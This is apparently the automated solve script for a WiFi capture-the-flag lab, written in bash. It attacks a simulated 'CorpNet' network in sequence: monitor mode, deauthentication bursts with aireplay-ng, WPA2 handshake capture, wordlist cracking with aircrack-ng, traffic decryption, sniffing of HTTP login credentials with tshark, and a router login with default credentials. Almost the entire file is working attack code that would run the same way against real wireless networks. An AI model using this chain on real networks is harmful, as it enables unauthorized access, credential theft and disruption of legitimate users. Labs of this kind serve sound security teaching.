#!/bin/bash
# =============================================================
# FULL AUTOMATED SOLVE SCRIPT (for reference / verification)
# Run from the attacker container: bash /opt/scripts/solve-wpa2.sh
# =============================================================
set -e

IFACE="wlan1"
LOOT="/opt/loot"
SESSION="solve"
mkdir -p "$LOOT"

# Kill any leftover tmux session and stale files
tmux kill-session -t "$SESSION" 2>/dev/null || true
rm -f "$LOOT/scan"* "$LOOT/capture"* 2>/dev/null || true

echo "========================================="
echo "  WiFi Lab — Automated Solve Script"
echo "========================================="

# Step 1: Put interface in monitor mode
echo "[1/6] Enabling monitor mode on $IFACE..."
ip link set "$IFACE" down
iw dev "$IFACE" set type monitor
ip link set "$IFACE" up
sleep 1

# Step 2: Find the AP and wait for client traffic
echo "[2/6] Scanning for CorpNet..."
tmux new-session -d -s "$SESSION" \
    "airodump-ng $IFACE --output-format csv -w $LOOT/scan 2>/dev/null"

# Wait until we see the client associated with CorpNet in the CSV
echo "    Waiting for client to appear..."
TIMEOUT=120
ELAPSED=0
CLIENT_MAC=""
while [ -z "$CLIENT_MAC" ]; do
    sleep 3
    ELAPSED=$((ELAPSED + 3))
    BSSID=$(grep "CorpNet" "$LOOT/scan-01.csv" 2>/dev/null | grep -v "CorpNet-Legacy" | head -1 | cut -d',' -f1 | xargs)
    if [ -n "$BSSID" ]; then
        # Station section: client MAC is in column 1, associated BSSID is in column 6
        CLIENT_MAC=$(awk -F',' -v bssid="$BSSID" '
            $6 ~ bssid && $1 !~ bssid { gsub(/^ +| +$/, "", $1); print $1; exit }
        ' "$LOOT/scan-01.csv" 2>/dev/null)
    fi
    if [ "$ELAPSED" -ge "$TIMEOUT" ]; then
        echo "[!] Timed out waiting for client. Using broadcast deauth..."
        break
    fi
    printf "    Waiting... (%ds)\r" "$ELAPSED"
done
echo ""

tmux send-keys -t "$SESSION" C-c
sleep 2
tmux kill-session -t "$SESSION" 2>/dev/null || true

if [ -z "$BSSID" ]; then
    BSSID="FF:FF:FF:FF:FF:FF"
fi
echo "    BSSID:  $BSSID"
echo "    Client: ${CLIENT_MAC:-broadcast}"

# Step 3: Capture handshake — deauth and wait for handshake in capture file
echo "[3/6] Capturing handshake (deauthing client to force reconnect)..."

tmux new-session -d -s "$SESSION" \
    "airodump-ng -c 6 --bssid $BSSID -w $LOOT/capture $IFACE 2>/dev/null"
sleep 3

# Poll for handshake — deauth periodically until we get it
TIMEOUT=120
ELAPSED=0
HANDSHAKE=0
DEAUTH_COUNT=0
while [ "$HANDSHAKE" -eq 0 ] && [ "$ELAPSED" -lt "$TIMEOUT" ]; do
    DEAUTH_COUNT=$((DEAUTH_COUNT + 1))
    echo "    Deauth burst #${DEAUTH_COUNT}..."
    if [ -n "$CLIENT_MAC" ]; then
        aireplay-ng -0 5 -a "$BSSID" -c "$CLIENT_MAC" "$IFACE" 2>/dev/null || true
    else
        aireplay-ng -0 5 -a "$BSSID" "$IFACE" 2>/dev/null || true
    fi

    sleep 10
    ELAPSED=$((ELAPSED + 15))

    # Check if handshake was captured
    if [ -f "$LOOT/capture-01.cap" ]; then
        if aircrack-ng "$LOOT/capture-01.cap" 2>&1 | grep -q "1 handshake"; then
            HANDSHAKE=1
            echo "    Handshake captured!"
        fi
    fi
done

tmux send-keys -t "$SESSION" C-c
sleep 2
tmux kill-session -t "$SESSION" 2>/dev/null || true

if [ "$HANDSHAKE" -eq 0 ]; then
    echo "[!] Could not capture handshake after ${TIMEOUT}s."
    echo "    Try running manually — see /opt/cheatsheet.txt"
    exit 1
fi

# Step 4: Crack the handshake
echo "[4/6] Cracking WPA2 handshake..."
RESULT=$(aircrack-ng -w /opt/wordlists/rockyou-top10k.txt -b "$BSSID" "$LOOT/capture-01.cap" 2>&1 | grep "KEY FOUND" || true)
# Extract password: match the last [ ... ] on the KEY FOUND line
PASSWORD=$(echo "$RESULT" | sed -n 's/.*\[ \(.*\) \]/\1/p' | tail -1)
echo "    Cracked password: $PASSWORD"

if [ -z "$PASSWORD" ]; then
    echo "[!] Crack failed (handshake captured but key not in wordlist?)."
    exit 1
fi

# Step 5: Decrypt capture and extract HTTP credentials with airdecap-ng
echo "[5/6] Decrypting capture with airdecap-ng..."
airdecap-ng -e "CorpNet" -p "$PASSWORD" "$LOOT/capture-01.cap" 2>&1 || true

DECRYPTED="$LOOT/capture-01-dec.cap"
if [ ! -f "$DECRYPTED" ]; then
    echo "[!] Decrypted file not found."
else
    echo "    Decrypted file: $DECRYPTED"

    # Extract HTTP credentials from decrypted traffic
    echo "    Extracting HTTP credentials..."
    CREDS=$(tshark -r "$DECRYPTED" -Y "http.request.method == POST" \
        -T fields -e http.file_data 2>/dev/null | grep -oP 'username=\w+&password=\w+' | head -1 || true)
    if [ -z "$CREDS" ]; then
        # Fallback: try strings
        CREDS=$(strings "$DECRYPTED" | grep -oP 'username=\w+&password=\w+' | head -1 || true)
    fi
    if [ -n "$CREDS" ]; then
        echo "    Sniffed credentials: $CREDS"
    else
        echo "    (No HTTP POST found in capture — client may not have sent one during capture window)"
        echo "    Using known creds: admin/admin"
    fi
fi

# Step 6: Connect to the network and get the flag
echo "[6/6] Connecting to CorpNet and accessing router..."
ip link set "$IFACE" down
iw dev "$IFACE" set type managed
ip link set "$IFACE" up
sleep 1

# Write wpa_supplicant config to a file (process substitution doesn't work reliably with -B)
wpa_passphrase "CorpNet" "$PASSWORD" > /tmp/wpa_solve.conf
wpa_supplicant -i "$IFACE" -c /tmp/wpa_solve.conf -D nl80211 -B 2>/dev/null || true
sleep 5
dhclient "$IFACE" 2>/dev/null || true
sleep 3

MY_IP=$(ip addr show "$IFACE" | grep "inet " | awk '{print $2}' | cut -d/ -f1)
echo "    Got IP: $MY_IP"

if [ -z "$MY_IP" ]; then
    echo "[!] Could not get IP. Try connecting manually."
    exit 1
fi

# Get the flag
FLAG=$(curl -s -c /tmp/cookies -b /tmp/cookies \
    -d "username=admin&password=admin" \
    -L http://10.0.0.1/login | grep -oP 'FLAG\{[^}]+\}' || true)

if [ -n "$FLAG" ]; then
    echo ""
    echo "========================================="
    echo "  FLAG CAPTURED: $FLAG"
    echo "========================================="
else
    echo "[!] Could not extract flag. Try manually: curl http://10.0.0.1/"
fi

# Cleanup
rm -f /tmp/wpa_solve.conf "$LOOT/scan"* 2>/dev/null || true
